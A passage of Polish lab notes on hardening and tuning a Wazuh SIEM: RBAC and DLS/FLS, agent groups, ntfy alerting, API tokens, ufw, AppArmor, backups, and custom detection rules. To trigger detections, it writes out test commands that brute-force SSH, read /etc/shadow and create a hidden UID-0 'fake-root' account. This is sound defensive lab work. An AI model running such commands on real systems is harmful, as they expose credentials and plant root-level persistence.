- zapis: `curl -sk -u soc-analityk -X PUT 'https://127.0.0.1:9200/test-zapis/_doc/1' -d '{"x":1}'`
  → `status:403`, `security_exception: no permissions for [indices:data/write/index]` ✔

![Ćw.3 — dowód read-only: count OK, PUT 403](./screeny/sesja3/cw3-readonly-curl-proof.png)

### Ćw.4 — DLS i FLS (segmentacja „team-only" + ukrycie pola)

**Cel:** pokazać ograniczenie **widoczności** po stronie indeksera:
- **DLS (Document Level Security)** — które **wiersze/alerty** widać (filtr dokumentów),
- **FLS (Field Level Security)** — które **pola** widać (ukrycie np. adresów IP).

Scenariusz: analityk „Team Windows" widzi **tylko** alerty z `lab-win` i **bez** pola
`agent.ip`.

**Rola `team-win-ro`** (Indexer management → Security → Roles):
- cluster `cluster_composite_ops`; index `wazuh-alerts-*` + `wazuh-*` → `read`;
  tenant `global_tenant` → Read only.
- **DLS** (pole „Document level security"):
  ```json
  { "bool": { "must": { "match": { "agent.name": "lab-win" } } } }
  ```
- **FLS**: tryb **Exclude**, pole `agent.ip`. (Zasada: nie wykluczać pola, którego
  używa DLS — tu DLS działa na `agent.name`, FLS ukrywa `agent.ip`, więc OK.)

**Konto `analityk-win`** zmapowane na **`team-win-ro`** + **`kibana_user`** (od razu,
z lekcji Ćw.3 — bez `kibana_user` byłoby „Something went wrong").

**Weryfikacja (Discover jako `analityk-win`):**
- **DLS:** wszystkie trafienia to `agent.name: lab-win`; `agent.name: lab-linux`
  w pasku wyszukiwania → **0 hits** (konto fizycznie nie widzi innych agentów).
- **FLS:** w rozwiniętych dokumentach **brak pola `agent.ip`**.

> Pole użyte w DLS (`agent.name`) **musi być w alercie** — dlatego użyto istniejącego
> `agent.name`, a nie etykiety. W produkcji częściej filtruje się po
> `agent.labels.group` (etykieta nadawana w grupie przez `agent.conf` — łączy się z
> Ćw.6); samo przypisanie agenta do grupy nie wystarcza, alert musi **nieść** etykietę.

![Ćw.4 — rola team-win-ro (DLS+FLS)](./screeny/sesja3/cw4-rola-team-win-ro.png)
![Ćw.4 — Discover: tylko lab-win, bez agent.ip](./screeny/sesja3/cw4-dls-fls-tylko-lab-win.png)

**Blok A (Ćw.1–4) ukończony (22.12.2026):** przegląd kont, konto read-only
`soc-analityk` (indekser + API Wazucha `readonly` + `kibana_user`), DLS/FLS dla
`analityk-win`. Dowody: Discover + `curl` 403.

### Ćw.6 — grupy agentów, `agent.conf`, `merged.mg`

**Koncepcja.** Zamiast konfigurować każdego agenta osobno (jego `ossec.conf`), tworzysz
**grupę**, wrzucasz konfigurację **raz** do `agent.conf` grupy, a manager scala ją do
pliku **`merged.mg`** i **sam rozsyła** do wszystkich członków po porcie 1514. Dodanie
kolejnego agenta = automatycznie ta sama konfiguracja.

**Gdzie leży `merged.mg`:**
- manager (nadawca): `/var/ossec/etc/shared/<grupa>/merged.mg` (generuje `wazuh-remoted`),
- agent Linux (odbiorca): `/var/ossec/etc/shared/merged.mg`,
- agent Windows: `C:\Program Files (x86)\ossec-agent\shared\merged.mg`.
Agent co ~10 min porównuje hash; przy różnicy pobiera nowy plik i stosuje bez restartu.
Agent w wielu grupach dostaje **połączony** `merged.mg` (katalog `multigroups`).

**Co zrobiliśmy (dwie grupy, dwa różne configi):**
- **`team-win`** → `lab-win (002)` + `DC01 (003)`; `agent.conf` z etykietą
  `group=team-win`. Pokazuje **jeden config → wielu agentów**.
- **`sensors`** → `artex (004)`; `agent.conf` z `group=sensors` + `rola=suricata-nids`.
  Pokazuje **różnicowanie per grupa**.

Komendy (manager): `agent_groups -a -g <grupa> -q` (utwórz),
`agent_groups -a -i <id> -g <grupa> -q` (przypisz), `agent_groups -l -g <grupa>` (lista).
Plik grupy: `/var/ossec/etc/shared/<grupa>/agent.conf` (właściciel `wazuh:wazuh`, `660`).

**Weryfikacja end-to-end:** po restarcie agenta artex (wymuszenie pobrania `merged.mg`)
i drobnym triggerze (nieudane SSH `wazuhtest@localhost` → reguła 5710) w Discover alerty
niosą etykiety: `DC01 → agent.labels.group: team-win`, `artex → agent.labels.group:
sensors` + `agent.labels.rola: suricata-nids`. ✔

> Etykieta `agent.labels.group` to „produkcyjna" wersja DLS z Ćw.4 — teraz agent sam
> stempluje alerty przynależnością do zespołu. `eve.json` artexa zostaje na razie lokalnie
> (nie ruszamy żywego potoku Fazy 6); centralizacja `eve.json` przez `agent.conf` to
> osobny, ostrożny krok na później.

![Ćw.6 — merged.mg grupy team-win](./screeny/sesja3/cw6-merged-mg-team-win.png)
![Ćw.6 — merged.mg grupy sensors](./screeny/sesja3/cw6-merged-mg-sensors.png)
![Ćw.6 — etykiety w alertach (team-win, sensors)](./screeny/sesja3/cw6-etykiety-w-alertach.png)

### Ćw.7 — proaktywny monitoring + powiadomienia (ntfy.sh)

**Koncepcja.** Zamiast klikać w dashboard, OpenSearch Alerting **sam** obserwuje indeks
alertów (monitor uruchamiany co 1 min), a gdy spełni się **warunek**, odpala **akcję**
(webhook do komunikatora). Próg chroni przed „alert fatigue".

**Kanał powiadomień — ntfy.sh (darmowy, bez konta):**
- temat (topic) = fragment URL `https://ntfy.sh/<topic>`, działa jak hasło (kto zna URL,
  ten czyta i może wysyłać) — w produkcji daj długą losową końcówkę,
- subskrypcja: apka ntfy na telefonie albo otwarta karta przeglądarki,
- test z serwera: `curl -d "tekst" ntfy.sh/<topic>`.
- W Wazuhu: **Notifications → Channels → Create channel → Custom webhook**,
  Method `POST`, URL `https://ntfy.sh/<topic>`, nagłówki: `Content-Type: text/plain`,
  `Title: Wazuh - SecOpsLab`, `Priority: high` (ntfy czyta te nagłówki).

**Monitor (`wysokie-alerty`)** — **Alerting → Create monitor**:
- Per query monitor, **Extraction query editor** (pole „Time field" w Visual editor nie
  wczytywało się — pułapka; w trybie extraction czas podajemy w JSON):
  ```json
  { "size": 0, "query": { "bool": { "filter": [
    { "range": { "timestamp": { "gte": "now-1m", "lte": "now" } } },
    { "range": { "rule.level": { "gte": 10 } } }
  ] } } }
  ```
- harmonogram: co 1 minutę; indeks `wazuh-alerts-*`,
- **Trigger** `wysokie-alerty-trigger`, warunek `ctx.results[0].hits.total.value > 0`,
- **Action**: kanał `ntfy-alerty`, szablon Mustache (`{{ctx.monitor.name}}` itd.).

**Test end-to-end (pełny łańcuch Purple Team):** brute-force SSH na artex (8–10 nieudanych
logowań `bad*@localhost`) → Wazuh reguła **5712 „sshd: brute force"** (**level 10**,
MITRE T1110) z etykietami `group: sensors` → filebeat → indeks → monitor łapie w ≤1 min →
**powiadomienie na ntfy**. ✔

> **Pułapka diagnostyczna:** `Errors: 0` przy braku powiadomienia **nie** znaczy „brak
> akcji" — akcja była podpięta poprawnie. Dowód: „Send test message" na poziomie akcji
> dochodził. Pierwsze pudło było chwilowe (timing/zapis); po `Update` monitora kolejny
> brute-force dał powiadomienie od razu. Lekcja: weryfikować tor akcją „Send test message",
> nie zgadywać z `Errors`.

![Ćw.7 — kanał Custom webhook ntfy](./screeny/sesja3/cw7-kanal-ntfy-webhook.png)
![Ćw.7 — powiadomienie ntfy na telefonie](./screeny/sesja3/cw7-ntfy-powiadomienie-telefon.png)
![Ćw.7 — zapytanie monitora (extraction query)](./screeny/sesja3/cw7-monitor-query-json.png)
![Ćw.7 — trigger + akcja z kanałem ntfy-alerty](./screeny/sesja3/cw7-trigger-akcja-kanal.png)
![Ćw.7 — alert odpalony (Alerting → Alerts)](./screeny/sesja3/cw7-alert-odpalony.png)
![Ćw.7 — powiadomienia ntfy end-to-end (z licznikiem alertów)](./screeny/sesja3/cw7-ntfy-alerty-end-to-end.png)

### Ćw.8 — API Wazucha (token Bearer) + Dev Tools

**Koncepcja.** Wazuh ma REST API na porcie **55000** (osobny od indeksera 9200).
Uwierzytelnienie: hasło leci **raz** po token **JWT** (ważny czasowo), potem każde żądanie
niesie nagłówek `Authorization: Bearer <token>`. API lokalnie (`127.0.0.1:55000`) — port
zamknięty zaporą z zewnątrz.

**Część A — token przez CLI** (na serwerze; hasło użytkownika `wazuh` podawane
interaktywnie, `curl -u wazuh` bez hasła):
```bash
TOKEN=$(curl -s -k -u wazuh -X POST "https://127.0.0.1:55000/security/user/authenticate?raw=true")
echo "${TOKEN:0:40}..."                                   # eyJhbGci... (JWT)
curl -s -k -X GET "https://127.0.0.1:55000/agents?pretty=true&limit=3&select=id,name,status" \
  -H "Authorization: Bearer $TOKEN"                        # error:0, lista agentów
```

**Część B — Dev Tools** (Server management → Dev Tools, konsola **API Wazucha**, nie
OpenSearch): dashboard sam obsługuje token.
```
GET /agents?select=id,name,ip,status     # wszystkich 5 agentów; limit=N stronicuje, total_affected_items mówi ile jest
GET /manager/info                        # wersja/info managera
GET /manager/status                      # stan usług Wazucha
```

**Część C — utwardzenie API** (w Dev Tools):
```
GET /security/config                     # auth_token_exp_timeout: 900 (15 min), rbac_mode: white
PUT /security/config
{ "auth_token_exp_timeout": 3600 }       # zmiana czasu życia tokenu
```
- `rbac_mode: white` = **whitelist** (domyślnie zabronione, dostęp tylko wprost nadany) —
  bezpieczny tryb RBAC.
- Zmiana `auth_token_exp_timeout` unieważnia istniejące tokeny (trzeba pobrać nowy).

**Przegląd `api.yaml`** (`/var/ossec/api/configuration/api.yaml`): plik to goły szablon —
wszystko zakomentowane, czyli **wartości domyślne**. Blok „Access parameters":
`max_login_attempts: 50`, `block_time: 300`, `max_request_per_minute: 300`.

> **Wniosek bezpieczeństwa (świadoma odmowa wykonania karty 1:1):** karta Securitum każe
> **podnieść** limity (100 / 500) — ale to **osłabia** ochronę (łatwiejszy brute-force i DoS
> na API). Domyślne 50/300/300 to już rozsądny hardening, a port 55000 jest zamknięty
> zaporą. Dlatego **limitów nie podnosimy** — zostawienie domyślnych jest lepszą decyzją
> niż ślepe wykonanie instrukcji. (Analogicznie: krótszy `auth_token_exp_timeout` = bezpieczniej;
> 3600 zrobiono zgodnie z kartą, ale dla ostrego hardeningu dałoby się mniej, np. 300.)

![Ćw.8 — token JWT przez CLI + GET /agents](./screeny/sesja3/cw8-token-jwt-cli.png)
![Ćw.8 — Dev Tools: wszyscy agenci przez API](./screeny/sesja3/cw8-devtools-agenci.png)
![Ćw.8 — timeout tokenu zmieniony na 3600](./screeny/sesja3/cw8-token-timeout-3600.png)

### Ćw.9 — zapora (ufw)

**Stan wyjściowy** (ufw z Sesji 1): `Status: active`, **Default: deny (incoming)** —
fundament hardeningu. Otwarte: `22/tcp`, `443/tcp`, `1514:1515/tcp` z „Anywhere" oraz
`514/tcp` już zawężone do `192.168.180.0/24`. Porty **55000 (API)** i **9200 (indekser)**
nieotwarte = niedostępne z zewnątrz. Backend ufw = nftables (lo accept,
established/related accept, invalid drop, ICMP).

**Hardening — least exposure.** Cały legalny ruch (admin po SSH, dashboard, agenci,
enrollment) przychodzi z sieci zarządzania `192.168.180.0/24`, więc zawężamy tam trzy
reguły „Anywhere" (jak już było z 514).

**Weryfikacja źródła PRZED zmianą (anty-lockout).** Kluczowe: zapora filtruje po adresie,
który **widzi serwer**. `ss -tn state established` pokazał, że SSH admina przychodzi z
`192.168.180.1` (host/VMnet8) — **w** podsieci, nie `127.0.0.1`. Agenci (`.10/.50/.51/.143`)
też w podsieci. Czyli zawężenie bezpieczne. (Mit „łączę się z localhosta" obalony faktami.)

**Bezpieczna procedura ufw** (dla każdego portu: najpierw dodaj zawężoną, przetestuj NOWYM
SSH, potem skasuj szeroką; reguła `established,related` chroni bieżącą sesję):
```bash
sudo ufw allow from 192.168.180.0/24 to any port 22 proto tcp
# TEST: nowe `ssh grzegorz@192.168.180.142` musi wejść
sudo ufw delete allow 22/tcp
sudo ufw allow from 192.168.180.0/24 to any port 443 proto tcp
sudo ufw delete allow 443/tcp
sudo ufw allow from 192.168.180.0/24 to any port 1514:1515 proto tcp
sudo ufw delete allow 1514:1515/tcp
sudo ufw status verbose
```

**Wynik:** wszystkie 4 porty (22/443/514/1514:1515) → `192.168.180.0/24`; zniknęły wpisy
„Anywhere" i „Anywhere (v6)" (nowe reguły są IPv4-only → domknięta ekspozycja IPv6). Bez
lockoutu (sesja admina żyła cały czas).

> **Uwaga dot. repo:** prywatne IP `192.168.x.x` (RFC 1918) są OK w publicznym repo — nie
> identyfikują nikogo. Poza repo trzymamy prawdziwe domeny, publiczne IP, dane osobowe,
> hasła, klucze/certy.

![Ćw.9 — ufw zawężone do podsieci zarządzania](./screeny/sesja3/cw9-ufw-zawezone-podsiec.png)

---

### Ćw.10 — izolacja procesu (AppArmor), backup i zgodność

Ubuntu używa **AppArmor** (MAC), nie SELinuksa (`which getenforce sestatus` → nic). `aa-status`:
moduł załadowany, wiele profili w enforce (m.in. `chronyd`, `rsyslogd` zamknięte), brak profilu
dla procesów Wazucha (domyślnie — confine złożonej apki jest zaawansowany i ryzykowny).

**A. Profil AppArmor dla `wazuh-logcollector` (tryb nauki = complain).** Świadomie **nie**
robimy enforce dla całego Wazucha (manager = ~10 demonów, setki ścieżek, wysokie ryzyko awarii
jak przy filebeacie). Zamiast tego budujemy profil dla **jednego** demona i zostawiamy w
**complain** (loguje, nie blokuje → zero ryzyka).

Czym jest `wazuh-logcollector`: „oczy" Wazucha — czyta źródła logów (pliki, journald,
`eve.json`) i wypycha zdarzenia do managera gniazdem `/var/ossec/queue/sockets/queue`. To
komponent Wazucha (bez agenta go nie ma); logi systemowe tworzą journald/rsyslog niezależnie.

```bash
sudo apt-get install -y apparmor-utils        # aa-complain, aa-logprof, aa-genprof
# minimalny profil w complain:
sudo tee /etc/apparmor.d/var.ossec.bin.wazuh-logcollector >/dev/null <<'EOF'
include <tunables/global>
/var/ossec/bin/wazuh-logcollector flags=(complain) {
  include <abstractions/base>
}
EOF
sudo apparmor_parser -r /etc/apparmor.d/var.ossec.bin.wazuh-logcollector
sudo aa-status | grep logcollector            # widoczny w complain mode
sudo systemctl restart wazuh-manager          # logcollector startuje pod profilem
```

**Jak AppArmor „widzi" proces.** W complain każde dotknięcie pliku spoza profilu jądro loguje
jako `apparmor="ALLOWED"` z polem `profile="/var/ossec/bin/wazuh-logcollector"` (jądro samo
stempluje wpis nazwą profilu — dlatego `aa-logprof` wie, do którego profilu je dopisać).
`sudo dmesg | grep logcollector` ujawnił realne zachowanie: czyta `/var/log/dpkg.log`,
`/var/log/journal/*/system.journal`, `active-responses.log`; pisze (`sendmsg`) do gniazda
`queue`. W **enforce** te same linie byłyby `DENIED` → logcollector oślepłby. Dlatego profil
**zawsze** zaczyna się od complain.

**`aa-logprof`** czyta audyt i interaktywnie proponuje reguły (A=Allow, G=Glob, S=Save). Przy
journalu z UUID → **glob** `/var/log/journal/** r,` (nie sztywny UUID, nie za szerokie
`/var/**`). Zasada: globuj najwęziej, by łapać zmienną część.

Profil po wyczyszczeniu (usunięte `owner /var/ r,` i `include <abstractions/opencl-pocl>` —
szum z globowania/abstrakcji; `capability dac_read_search` zostaje — potrzebna do czytania
plików roota jako user `wazuh`). **Nadal `flags=(complain)`.** Sieroty `//opencl_*` i runtime
`//null-*` w `aa-status` to stan jądra, nieszkodliwy, znika po reboocie — plik jest źródłem prawdy.

Werdykt: jako ćwiczenie — OK; jako enforce produkcyjny — niegotowe (wymaga długich testów pod
obciążeniem). Produkcyjnie rzadko confine'uje się złożone apki jak Wazuh (koszt/ryzyko > korzyść).

![Ćw.10 — AppArmor: audyt complain (ALLOWED)](./screeny/sesja3/cw10-apparmor-audit-complain.png)
![Ćw.10 — AppArmor: profil wygenerowany przez aa-logprof](./screeny/sesja3/cw10-apparmor-profil-wygenerowany.png)
![Ćw.10 — AppArmor: profil po wyczyszczeniu](./screeny/sesja3/cw10-apparmor-profil-wyczyszczony.png)

**B. Backup konfiguracji + weryfikacja.** Lekki, celny backup kluczowych plików (nie całego
systemu), z datą. Zawiera sekrety (`client.keys`, certy) → **zostaje na serwerze, poza repo**.

```bash
BKP=~/wazuh-backup-$(date +%F_%H%M); mkdir -p "$BKP"   # UWAGA: pusta $BKP → ścieżka zwija się do /
sudo tar czf "$BKP/wazuh-config.tar.gz" --ignore-failed-read \
  /var/ossec/etc/ossec.conf /var/ossec/etc/client.keys \
  /var/ossec/etc/rules/local_rules.xml /var/ossec/etc/decoders/local_decoder.xml \
  /var/ossec/etc/shared \
  /etc/filebeat/filebeat.yml /etc/filebeat/certs \
  /etc/wazuh-indexer/opensearch.yml /etc/wazuh-dashboard/opensearch_dashboards.yml
sudo chown $USER:$USER "$BKP/wazuh-config.tar.gz"
tar tzf "$BKP/wazuh-config.tar.gz"            # WERYFIKACJA (backup bez sprawdzenia to nie backup)
```

Spakowane: `client.keys`, wszystkie grupy w `shared/` (team-win, sensors, windows, linux,
default+CIS), `filebeat.yml`+certy (to, co wyparowało w Fazie 6!), reguły/dekodery, konfig
indeksera i dashboardu. `tar` usuwa wiodący `/` → ścieżki **względne** w archiwum. Odtworzenie:
`sudo tar xzf <backup>.tar.gz -C /` (bazę `/` + względne ścieżki w archiwum = oryginalne
miejsca), potem `restart wazuh-manager filebeat`. Bezpieczniej: najpierw rozpakować do
pustego folderu testowego i obejrzeć. Produkcyjnie: kopia **poza** serwerem (zasada 3-2-1).

**Pułapki (zaobserwowane):** (1) pusta zmienna `$BKP` (pominięty `mkdir`) → archiwum trafiło
do `/wazuh-config.tar.gz` zamiast `~/...`; naprawa: `mkdir` + `mv`. (2) `merged.mg` w każdej
grupie to **scalona paczka generowana przez managera** (`!<rozmiar> nazwa` = separatory plików:
domyślny `ar.conf` + Twój `agent.conf`) — edytuje się tylko `agent.conf`, nigdy `merged.mg`.

**C. Moduł zgodności (Regulatory Compliance).** Menu: `Security operations → PCI DSS` (też
NIST 800-53, HIPAA, GDPR, TSC). Filtr `rule.pci_dss: exists` — pulpit **agreguje pola
zgodności z reguł** (każda reguła ma `<pci_dss>`, `<nist_800_53>`, `<hipaa>`…). To **nie**
certyfikat zgodności, tylko mapowanie wykryć na kontrole. Dla `artex` top wymagania: **11.4**
(IDS/IPS — to nasza **Suricata z Fazy 6**), **10.2.4** (nieudane logowania — nasz **brute-force
5712**), 10.2.5 (uwierzytelnianie/PAM), 10.6.1 (przegląd logów/anomalie), 10.2.6 (start/stop
audytu). Zakładki: Dashboard / Controls (mapa pokrycia kontroli) / Events (surowe alerty).
Powiązanie: SCA (`Endpoint security → Configuration Assessment`) = „czy system dobrze
skonfigurowany wg CIS"; Compliance = „które zdarzenia odnoszą się do regulacji".

![Ćw.10 — moduł zgodności PCI DSS (artex)](./screeny/sesja3/cw10-pci-dss-artex.png)

---

### Bonus — własna reguła podnosząca wagę backdoora (tuning Blue Team)

**Problem:** wszystkie alerty Suricaty idą przez jedną generyczną regułę Wazucha `86601`
(level 3) — backdoor (root-shell!) ma ten sam priorytet co ping. **Cel:** własna reguła
wykrywająca sygnaturę backdoora (`sid 2013188`) i nadająca level 12.

Reguła dopisana do `local_rules.xml` (wiele bloków `<group>` w pliku jest OK):
```xml
<group name="suricata,local,">
  <rule id="100700" level="12">
    <if_sid>86601</if_sid>
    <field name="alert.signature_id">^2013188$</field>
    <description>Suricata: EXPLOIT backdoor vsftpd 2.3.4 wykryty (sid 2013188, root-shell)</description>
    <mitre><id>T1190</id></mitre>
    <group>exploit,backdoor,attack,</group>
  </rule>
</group>
```
Mechanizm: `<if_sid>86601</if_sid>` = reguła-dziecko odpala się, gdy zadziała 86601, a
`<field>` zawęża do sygnatury 2013188 → nadpisuje level 3 swoim 12. `sid 2013188` pochodzi
z reguły ET Open „ET EXPLOIT VSFTPD Backdoor User Login Smiley" (zakres SID 2 000 000–2 099 999
= Emerging Threats; <1 mln = Snort; >3 mln = własne). `^...$` = dokładne dopasowanie.

Walidacja i wdrożenie (ważne: `wazuh-analysisd -t` tylko **testuje składnię**, nie przeładowuje
— reguły ładują się do pamięci dopiero przy **restarcie** managera):
```bash
sudo /var/ossec/bin/wazuh-analysisd -t        # test składni (INFO o rule tree ≠ błąd)
sudo systemctl restart wazuh-manager          # dopiero to ładuje regułę
```

**Pułapka (kluczowa) — dwie nazwy pola.** Pierwsza wersja z `data.alert.signature_id` NIE
łapała (alert dalej level 3). `wazuh-logtest` ujawnił, że na etapie reguł pole nazywa się
**`alert.signature_id`** (bez prefiksu `data.`). Prefiks `data.` jest dodawany dopiero w
**zaindeksowanym** alercie — stąd DQL w panelu używa `data.alert.signature_id`, a **reguła**
musi używać `alert.signature_id`. Diagnoza bez zgadywania:
```bash
echo '{"event_type":"alert","alert":{"signature_id":2013188,"signature":"..."}}' | sudo /var/ossec/bin/wazuh-logtest
# Phase 2 pokazuje realne nazwy pól (alert.signature_id: '2013188')
```

**Wynik (przed/po, ten sam atak):** `86601`/level 3 → **`100700`/level 12**. Backdoor
wypromowany z szumu do alertu wysokiej wagi.

![Bonus — logtest ujawnia nazwę pola alert.signature_id](./screeny/sesja3/bonus-logtest-pole-signature.png)
![Bonus — reguła 100700 nadaje level 12 (przed/po)](./screeny/sesja3/bonus-regula-100700-level12.png)

### Bonus 2 — reguła na fałszywego roota (UID=0) zbudowana pełną metodą

**Cel:** wykryć utworzenie konta z **UID=0** (drugi root = klasyczna persystencja atakującego)
i nadać level krytyczny. Ćwiczenie pokazuje **pełną metodę budowy reguły od zera**.

**Krok 1 — obserwacja zdarzenia.** Na artexie `sudo useradd -m wazuh-test-1`; linia w
`/var/log/auth.log`: `useradd[...]: new user: name=wazuh-test-1, UID=1001, GID=1001, ...`.

**Krok 2 — poznanie pól (logtest).** Linię przepuszczono przez silnik:
```bash
echo 'Dec 22 16:04:13 artex useradd[163176]: new user: name=wazuh-test-1, UID=1001, GID=1001, home=/home/wazuh-test-1, shell=/bin/sh, from=/dev/pts/1' | sudo /var/ossec/bin/wazuh-logtest
```
- **Phase 2** (pola dla reguły, bez `data.`): `dstuser`, `uid`, `gid`, `home`.
- **Phase 3**: wbudowana reguła **5902** „New user added" (level 8, MITRE T1136, mapowania
  PCI/HIPAA/NIST) **już łapie** każde dodanie użytkownika. Więc nie powielamy tego — robimy
  regułę na **groźny podtyp**: nowy user z UID=0.

**Krok 3 — reguła** (dopisana do `local_rules.xml`):
```xml
<group name="syslog,local,">
  <rule id="100710" level="14">
    <if_sid>5902</if_sid>
    <field name="uid">^0$</field>
    <description>KRYTYCZNE: utworzono uzytkownika z UID=0 (falszywy root - persystencja!)</description>
    <mitre><id>T1136</id></mitre>
    <group>adduser,privilege_escalation,attack,</group>
  </rule>
</group>
```
Wzorzec jak przy 100700: `<if_sid>5902</if_sid>` (dziecko reguły „nowy user") + `<field name="uid">^0$</field>`
(zawężenie do UID dokładnie 0) → nadpisuje level 8 swoim 14.

**Krok 4 — walidacja.** `wazuh-logtest` kompiluje ruleset **na świeżo**, więc logikę sprawdza
się **bez restartu** managera:
```bash
echo 'Dec 22 16:30:00 artex useradd[99999]: new user: name=fake-root, UID=0, GID=0, home=/home/fake-root, shell=/bin/bash, from=/dev/pts/1' | sudo /var/ossec/bin/wazuh-logtest
# Phase 3: id 100710, level 14  → logika OK
sudo /var/ossec/bin/wazuh-analysisd -t && sudo systemctl restart wazuh-manager   # załadowanie do żywego silnika
```

**Krok 5 — test na żywo.** `sudo useradd -o -u 0 -M fake-root` na artexie (`-o` = pozwól na
zduplikowany UID, `-u 0` = UID roota) → reguła 100710 strzeliła, level 14. `grep ':0:' /etc/passwd`
pokazał wtedy **dwie** linie z UID=0 (root + fake-root) — dowód drugiego roota.

**Pułapka (ta sama co przy 100700):** nazwę pola (`uid`) wzięto z **logtestu** (Phase 2), nie
z panelu — reguły używają nazw bez prefiksu `data.`. Dzięki temu zadziałała za pierwszym razem.

**Sprzątanie (IT Hygiene):** konta testowe usunięto — `userdel -r wazuh-test-1`; fałszywy root
wymaga `userdel -f fake-root` (zwykły `userdel` odmawia: UID=0 współdzieli procesy z rootem, w tym
PID 1, więc jest widziany jako „w użyciu"). Kontrola: `grep ':0:' /etc/passwd` → tylko `root`.

---

## Sesja 4 — endpoint security: telemetria, FIM, SCA, IT hygiene

Karta i mapowanie na lab: [sesja4/](./sesja4/) ([README](./sesja4/README.md),
[karta](./sesja4/Wazuh-Cwiczenia-Sesja4.md)). Hosty: **wazuh-srv** (manager),
**artex** = `lab-ubuntu` (realna VM, auditd/whodata OK), **lab-win**/**DC01** =
`lab-win11` (po Linuksie). `lab-linux`/k3s pomijamy (kontener bez auditd).

Kolejność: rdzeń Linux (P, A, C, D1-2, E2-3, F1-2) najpierw, Windows (B, D5, E4) osobno.
Postęp i wyniki uzupełniamy poniżej w trakcie pracy (jak Sesje 1–3).

### Postęp

- [x] P — paczka `materialy.zip` na managerze (`/root/materialy-4/`) i artexie (`~/materialy-4/`) + funkcje pomocnicze
- [x] A — 4 grupy (`linux`/`linux-ext`, `windows`/`windows-ext`), `agent.conf`, reguły, dekoder YARA, lista CDB, Active Response
- [x] B — Windows: Sysmon + PowerShell 4104 + audyt + FIM, wdrożone przez **AD/GPO** (JOWISZ + DC01)
- [x] C — Linux (artex): auditd + reguły, skrypty AR (kwarantanna, YARA), test sudo/SSH
- [x] D — FIM realtime z diff + whodata (test na `/etc/sudoers.d`), wykluczenia
- [x] E — SCA: własna polityka `lab_linux_baseline.yml` + hardening (50% → 83% → **100%**)
- [x] F — IT hygiene: kwarantanna po nazwie (100110→kwarantanna) + skan YARA po treści (100301→108001)
- [x] G — tuning: metodyka pomiar → zmiana → pomiar (60137 Logoff w 3 iteracjach + sdbinst/runc)

### Etap P — paczka i funkcje pomocnicze

Paczkę `materialy.zip` (skrypty, reguły, dekodery, profile) rozpakowaliśmy **poza repo**
(prawa autorskie): na managerze do `/root/materialy-4/`, na artexie do `~/materialy-4/`.
Funkcje pomocnicze (`pomocnicze.sh`) wczytuje się przez `source` — **per sesja powłoki**
(nowy terminal = trzeba `source` ponownie; stąd `agenty` nie działało w świeżym SSH —
zamiennik: `sudo /var/ossec/bin/agent_control -l`).

### Etap A — fundament na managerze (grupy, reguły, dekoder, CDB, Active Response)

Cały etap A to konfiguracja **managera** (wazuh-srv). Pliki Securitum kopiowaliśmy do
`/var/ossec/`, z zasadą: **nasze dotychczasowe reguły zostają nietknięte.**

**Grupy i profile** — 4 grupy, każda z `agent.conf` w `/var/ossec/etc/shared/<grupa>/`:
`linux` + `linux-ext` (bazowy + rozszerzony), `windows` + `windows-ext`. Manager scala
profile agenta w `merged.mg` i rozsyła (artex pobiera `linux` + `linux-ext`).

**Reguły i dekoder — w OSOBNYCH plikach** (nie dopisując do `local_rules.xml`):
- `/var/ossec/etc/rules/lab_s4_rules.xml`,
- `/var/ossec/etc/decoders/lab_s4_decoder.xml` (dekoder YARA).

Katalogi `etc/rules/` i `etc/decoders/` auto-ładują **wszystkie** pliki `.xml`, więc
osobny plik ładuje się obok naszego `local_rules.xml` — i nic nie nadpisuje naszych reguł
z Sesji 1–3 (100500 PowerShell, 100700 backdoor, 100710 fake-root…).

> **Pułapka — kolizja ID 100500.** Paczka miała własną regułę `100500` (Windows Defender),
> a u nas `100500` to już PowerShell 4104. Naprawa: `sed` zmienił regułę z paczki na
> `100502`. `wazuh-analysisd -t` potwierdził czysto (tylko linia INFO o progu drzewa reguł).

**Lista CDB (zakazane narzędzia)** — `/var/ossec/etc/lists/narzedzia-zakazane`, zarejestrowana
w `<ruleset>` w `ossec.conf`. **Active Response** — blok w `ossec.conf`: `white_list`
(`192.168.180.142`, `192.168.180.1`), komendy `kwarantanna` i `yara_linux`, powiązania
AR (`firewall-drop` dla 5712/5763, `kwarantanna` dla 100110, `yara_linux` dla 100300/100301).

Kopie przed zmianami: `local_rules.xml.bak-s4`, `ossec.conf.bak-s4`. artex dopięty do grup
→ `default, sensors, linux, linux-ext`.

### Etap C — telemetria na artexie (auditd + skrypty AR + YARA)

Etap C to konfiguracja **agenta** (artex). Manager rozdaje profile, ale **zależności i
skrypty wgrywa się na agenta** (nie pobierają się same — kwestia zaufania do źródła).

**C1 — instalacja i wdrożenie:**
```bash
sudo apt-get install -y auditd audispd-plugins yara jq
sudo cp ~/materialy-4/linux/wazuh.rules /etc/audit/rules.d/wazuh.rules
sudo augenrules --load && sudo systemctl enable --now auditd
sudo mkdir -p /opt/yara-rules && sudo cp ~/materialy-4/linux/lab.yar /opt/yara-rules/lab.yar
sudo cp ~/materialy-4/linux/kwarantanna ~/materialy-4/linux/yara.sh /var/ossec/active-response/bin/
sudo chown root:wazuh /var/ossec/active-response/bin/{kwarantanna,yara.sh}
sudo chmod 750 /var/ossec/active-response/bin/{kwarantanna,yara.sh}
sudo systemctl restart wazuh-agent
```

Weryfikacja (`auditctl -l`) pokazała reguły z **dwóch** źródeł:
- `-k audit-wazuh-*` → **nasze** reguły z `wazuh.rules` (zasilają `audit.log` → logcollector),
- `-k wazuh_fim` → watche założone **automatycznie przez whodata** (patrz etap D).

> **Pułapka — komunikat „Old style watch rules are slower".** To **info o wydajności**
> (watche `-w` są wolniejsze niż reguły syscall `-a`), nie błąd. Reguły ładują się poprawnie.

**C2 — test audytu.** Wywołane na artexie zdarzenia dotarły jako alerty:
```bash
sudo cat /etc/shadow > /dev/null   # → reguła 80784 (Read access /etc/shadow)
sudo id                            # → reguła 80792 (Command jako root)
```
Potwierdzone na managerze (alerty `80784`, `80792` od agenta `artex`, poziom 3). Łańcuch
**auditd → agent → manager → alert** działa.

> **Pułapka — brak `pkexec`.** Na Ubuntu 26.04 `pkexec` nie jest zainstalowany, więc watch
> `-w /usr/bin/pkexec -p x` nie ma czego złapać — test eskalacji przez pkexec pomijamy
> (albo `apt install pkexec`, jeśli potrzebny).

### Etap D — FIM realtime + diff + whodata

Profil `linux-ext` ma blok `<syscheck>` z `realtime="yes"`, `report_changes="yes"`
(diff) i — dla `/etc/sudoers.d`,`/etc/ssh` — `whodata="yes"`. **whodata nie jest osobnym
